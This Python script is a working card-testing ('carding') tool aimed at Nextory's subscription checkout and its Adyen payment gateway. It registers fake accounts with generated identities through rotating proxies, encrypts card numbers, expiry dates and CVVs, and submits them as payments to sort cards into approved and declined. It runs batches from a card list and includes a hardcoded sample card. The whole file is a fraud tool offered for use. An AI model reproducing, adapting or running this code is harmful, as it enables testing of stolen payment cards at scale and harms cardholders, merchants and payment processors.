import asyncio
import re, random, string, time, secrets, types, json, base64, hashlib, uuid
from os import urandom
from datetime import datetime, timezone
from concurrent.futures import ThreadPoolExecutor
from curl_cffi import requests as req
from faker import Faker
from cryptography.hazmat.primitives.asymmetric import padding as asym_padding
from cryptography.hazmat.primitives import hashes
from cryptography.hazmat.primitives.ciphers.aead import AESGCM
from cryptography.hazmat.backends import default_backend
from cryptography.hazmat.primitives.asymmetric.rsa import RSAPublicNumbers
import httpx

CLIENT_KEY     = "live_E6FVSAQXIJDJPDLHTJ45MQQCSA6SKVFE"
ADYEN_HOST     = "https://checkoutshopper-live.adyen.com"
ANALYTICS_HOST = "https://checkoutanalytics-live.adyen.com"
API_BASE       = "https://api.nextory.com"
SUB_ID         = "567"
UA             = "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/145.0.0.0 Safari/537.36"

BROWSER_INFO = {
    "acceptHeader": "*/*", "javaEnabled": False, "colorDepth": 32,
    "language": "es-ES", "screenHeight": 1080, "screenWidth": 1920,
    "userAgent": UA, "timeZoneOffset": 240,
}


def load_proxy(path: str = "proxies.txt") -> str:
    try:
        with open(path, "r", encoding="utf-8", errors="replace") as f:
            lines = [l.strip() for l in f if l.strip() and not l.strip().startswith("#")]
        if lines:
            return random.choice(lines)
    except FileNotFoundError:
        pass
    return ""


def proxy_url(proxy_str: str) -> str:
    if not proxy_str:
        return None
    raw = proxy_str.strip()
    if raw.startswith("https://"):
        return "http://" + raw[8:]
    return raw if raw.startswith("http://") else f"http://{raw}"


def fake_data() -> types.SimpleNamespace:
    EMAIL_DOMAINS = ('gmail.com', 'outlook.com', 'hotmail.com')
    fake = Faker("en_US")
    firstName = fake.first_name()
    lastName  = fake.last_name()
    password  = ''.join(random.choices(string.ascii_letters + string.digits, k=12)) + "!"
    return types.SimpleNamespace(
        f_name=firstName, l_name=lastName,
        mail=f"{firstName.lower()}{random.choice('._')}{lastName.lower()}{random.randint(1,999)}@{random.choice(EMAIL_DOMAINS)}",
        password=password,
    )


def verify_card(text: str) -> dict:
    parts  = re.split(r'\s*[|/,]\s*|\s+', text.strip())
    number, month, year, cvv = parts[0], parts[1].zfill(2), parts[2], parts[3]
    year   = f"20{year}" if len(year) == 2 else year
    if number.startswith("34") or number.startswith("37"):
        brand = "amex"
    elif number[0] == "4":
        brand = "visa"
    elif re.match(r"^5[1-5]|^2[2-7]\d{2}", number):
        brand = "mc"
    else:
        brand = "unknown"
    return {'number': number, 'month': month, 'year': year, 'cvv': cvv, 'brand': brand}


def b64u(b: bytes) -> str:
    return base64.urlsafe_b64encode(b).rstrip(b"=").decode()


def build_jwe(pub_key, plaintext: bytes) -> str:
    hdr    = b64u(b'{"alg":"RSA-OAEP-256","enc":"A256GCM","version":"1"}')
    cek    = urandom(32)
    enc_cek = pub_key.encrypt(cek, asym_padding.OAEP(
        mgf=asym_padding.MGF1(algorithm=hashes.SHA256()),
        algorithm=hashes.SHA256(), label=None))
    iv     = urandom(12)
    ct_tag = AESGCM(cek).encrypt(iv, plaintext, hdr.encode())
    ct, tag = ct_tag[:-16], ct_tag[-16:]
    return ".".join([hdr, b64u(enc_cek), b64u(iv), b64u(ct), b64u(tag)])


def encrypt_card(pub_key, cc: str, mes: str, ano: str, cvv: str) -> tuple:
    ts = datetime.now(timezone.utc).strftime("%Y-%m-%dT%H:%M:%S.%f")[:-3] + "Z"
    yr = ("20" + ano) if len(ano) == 2 else ano
    return (
        build_jwe(pub_key, json.dumps({"number":      cc,  "generationtime": ts}).encode()),
        build_jwe(pub_key, json.dumps({"expiryMonth": mes, "generationtime": ts}).encode()),
        build_jwe(pub_key, json.dumps({"expiryYear":  yr,  "generationtime": ts}).encode()),
        build_jwe(pub_key, json.dumps({"cvc":         cvv, "generationtime": ts}).encode()),
    )


def parse_response(raw: str) -> dict:
    try:
        d = json.loads(raw)
    except Exception:
        return {"success": False, "response": f"JSON error: {raw[:200]}", "apiResponse": "Error"}
    rc = d.get("resultCode", "")
    if rc == "Authorised":
        return {"success": True,  "response": "Authorised",            "apiResponse": "Approved! ✅"}
    if rc in ("Refused", "Error"):
        msg = d.get("refusalReason") or d.get("message") or rc
        return {"success": False, "response": msg,                      "apiResponse": "Declined! ❌"}
    if rc in ("IdentifyShopper", "ChallengeShopper", "RedirectShopper"):
        return {"success": False, "response": f"3DS [{rc}]",            "apiResponse": "Declined! ❌"}
    if rc == "Cancelled":
        return {"success": False, "response": "Cancelled",              "apiResponse": "Declined! ❌"}
    if rc in ("Pending", "Received"):
        return {"success": True,  "response": rc,                       "apiResponse": "Approved! ✅"}
    if d.get("action"):
        return {"success": False, "response": f'3DS [{d["action"].get("type","?")}]', "apiResponse": "Declined! ❌"}
    return {"success": False, "response": f"Unknown: {raw[:150]}", "apiResponse": "Error"}


async def run_card(card: dict, proxy: str) -> dict:
    hdrs_app = {
        "user-agent": "okhttp/4.12.0", "accept": "application/json",
        "content-type": "application/json", "x-app-version": "9.8.5",
        "x-application-id": "201", "x-country-code": "ES",
        "x-device-id": str(uuid.uuid4()), "x-locale": "es_ES", "x-model": "android",
    }

    async with httpx.AsyncClient(proxy=proxy, follow_redirects=True, timeout=45.0) as cl:
        reg = None
        for _ in range(8):
            data = fake_data()
            r = await cl.post(f"{API_BASE}/user/v1/registrations", headers=hdrs_app,
                              json={"user": {"email": data.mail, "password": data.password,
                                             "accept_newsletter": True, "token": ""}})
            if r.status_code in (200, 201):
                reg = r.json()
                break
            try:
                if r.json().get("error", {}).get("key") == "InvalidEmail":
                    continue
            except Exception:
                pass
            raise RuntimeError(f"Register {r.status_code}: {r.text[:150]}")
        if not reg:
            raise RuntimeError("Register failed after retries")

        login_token = reg.get("login_token", "")
        if not login_token:
            raise RuntimeError(f"No login_token: {json.dumps(reg)[:100]}")

        hdrs_auth = {**hdrs_app, "x-login-token": login_token}

        async with httpx.AsyncClient(follow_redirects=True, timeout=20.0) as cdn:
            kd = (await cdn.get(f"{ADYEN_HOST}/checkoutshopper/v1/clientKeys/{CLIENT_KEY}")).json()
        e_hex, n_hex = kd["publicKey"].split("|")
        pub_key = RSAPublicNumbers(int(e_hex, 16), int(n_hex, 16)).public_key(default_backend())

        checkout_attempt_id = ""
        try:
            async with httpx.AsyncClient(follow_redirects=True, timeout=15.0) as cdn:
                ar = await cdn.post(
                    f"{ANALYTICS_HOST}/checkoutanalytics/v3/analytics?clientKey={CLIENT_KEY}",
                    headers={"content-type": "application/json", "origin": "https://nextory.com"},
                    json={"version": "6.31.1", "platform": "Web", "locale": "es-ES",
                          "flavor": "dropin", "userAgent": {"value": UA},
                          "referrer": "https://nextory.com/"})
            checkout_attempt_id = ar.json().get("checkoutAttemptId", "")
        except Exception:
            pass
        if not checkout_attempt_id:
            checkout_attempt_id = f"{uuid.uuid4()}{int(time.time()*1000)}{hashlib.sha256(urandom(32)).hexdigest().upper()}"

        sr = await cl.post(f"{API_BASE}/obgateway/v1/register/payment/adyen/sessions",
                           headers=hdrs_auth,
                           json={"campaign_code": "", "subscription_id": SUB_ID, "channel": "WEB",
                                 "payment_info": {"return_url": f"https://nextory.com/es/register/payment-success?uuid={SUB_ID}"}})
        if sr.status_code != 200:
            raise RuntimeError(f"Session {sr.status_code}: {sr.text[:150]}")
        sd = sr.json()
        session_id, session_data = sd["session_id"], sd["session_data"]

        async with httpx.AsyncClient(follow_redirects=True, timeout=30.0) as cdn:
            su = await cdn.post(
                f"{ADYEN_HOST}/checkoutshopper/v1/sessions/{session_id}/setup?clientKey={CLIENT_KEY}",
                headers={"content-type": "application/json", "origin": "https://nextory.com"},
                json={"browserInfo": BROWSER_INFO, "sessionData": session_data})
        updated_sd = (su.json().get("sessionData") if su.status_code == 200 else None) or session_data

        enc_num, enc_mon, enc_yr, enc_cvv = encrypt_card(pub_key, card['number'], card['month'], card['year'], card['cvv'])

        async with httpx.AsyncClient(follow_redirects=True, timeout=45.0) as cdn:
            pr = await cdn.post(
                f"{ADYEN_HOST}/checkoutshopper/v1/sessions/{session_id}/payments?clientKey={CLIENT_KEY}",
                headers={"content-type": "application/json", "accept": "application/json, text/plain, */*",
                         "origin": "https://nextory.com", "referer": "https://nextory.com/", "user-agent": UA},
                json={"sessionData": updated_sd, "browserInfo": BROWSER_INFO, "origin": "https://nextory.com",
                      "paymentMethod": {"type": "scheme", "encryptedCardNumber": enc_num,
                                        "encryptedExpiryMonth": enc_mon, "encryptedExpiryYear": enc_yr,
                                        "encryptedSecurityCode": enc_cvv, "checkoutAttemptId": checkout_attempt_id}})
        return parse_response(pr.text)


async def process(text: str, retries: int = 0) -> dict:
    now_t = time.time()
    card  = verify_card(text)
    prx   = proxy_url(load_proxy())
    try:
        result     = await run_card(card, prx)
        total_time = round(time.time() - now_t, 2)
        return {"status": True, "success": result["success"], "response": result["response"],
                "apiResponse": result["apiResponse"], "time": total_time, "retries": str(retries), "gateway": "Adyen CCN"}
    except Exception as error:
        err_str = str(error)
        if retries < 3:
            return await process(text, retries=retries + 1)
        return {"status": False, "success": False, "response": err_str[:150], "retries": str(retries),
                "apiResponse": "Error", "gateway": "Adyen CCN"}


def load_ccs(path: str = "cc.txt") -> list[str]:
    try:
        with open(path, "r", encoding="utf-8", errors="replace") as f:
            return [ln.strip() for ln in f if ln.strip() and not ln.strip().startswith("#")]
    except FileNotFoundError:
        return []


async def run_massive(cc_path: str = "cc.txt") -> None:
    lines = load_ccs(cc_path)
    if not lines:
        print(f"[!] {cc_path} empty or not found.")
        return
    print(f"[*] @NovaVeb | {len(lines)} cards | concurrent=5")
    sem = asyncio.Semaphore(5)

    async def do(line: str) -> None:
        async with sem:
            out  = await process(line)
            api  = out.get("apiResponse", "")
            resp = out.get("response", "")
            print(f" {line} | {api} | {resp}")

    await asyncio.gather(*[do(ln) for ln in lines])


if __name__ == "__main__":
    import sys
    if len(sys.argv) > 1 and sys.argv[1] == "single":
        card = sys.argv[2] if len(sys.argv) > 2 else "5556960180101240|12|2027|826"
        async def _single():
            out  = await process(card)
            api  = out.get("apiResponse", "")
            resp = out.get("response", "")
            print(f" {card} | {api} | {resp}")
        asyncio.run(_single())
    else:
        asyncio.run(run_massive())
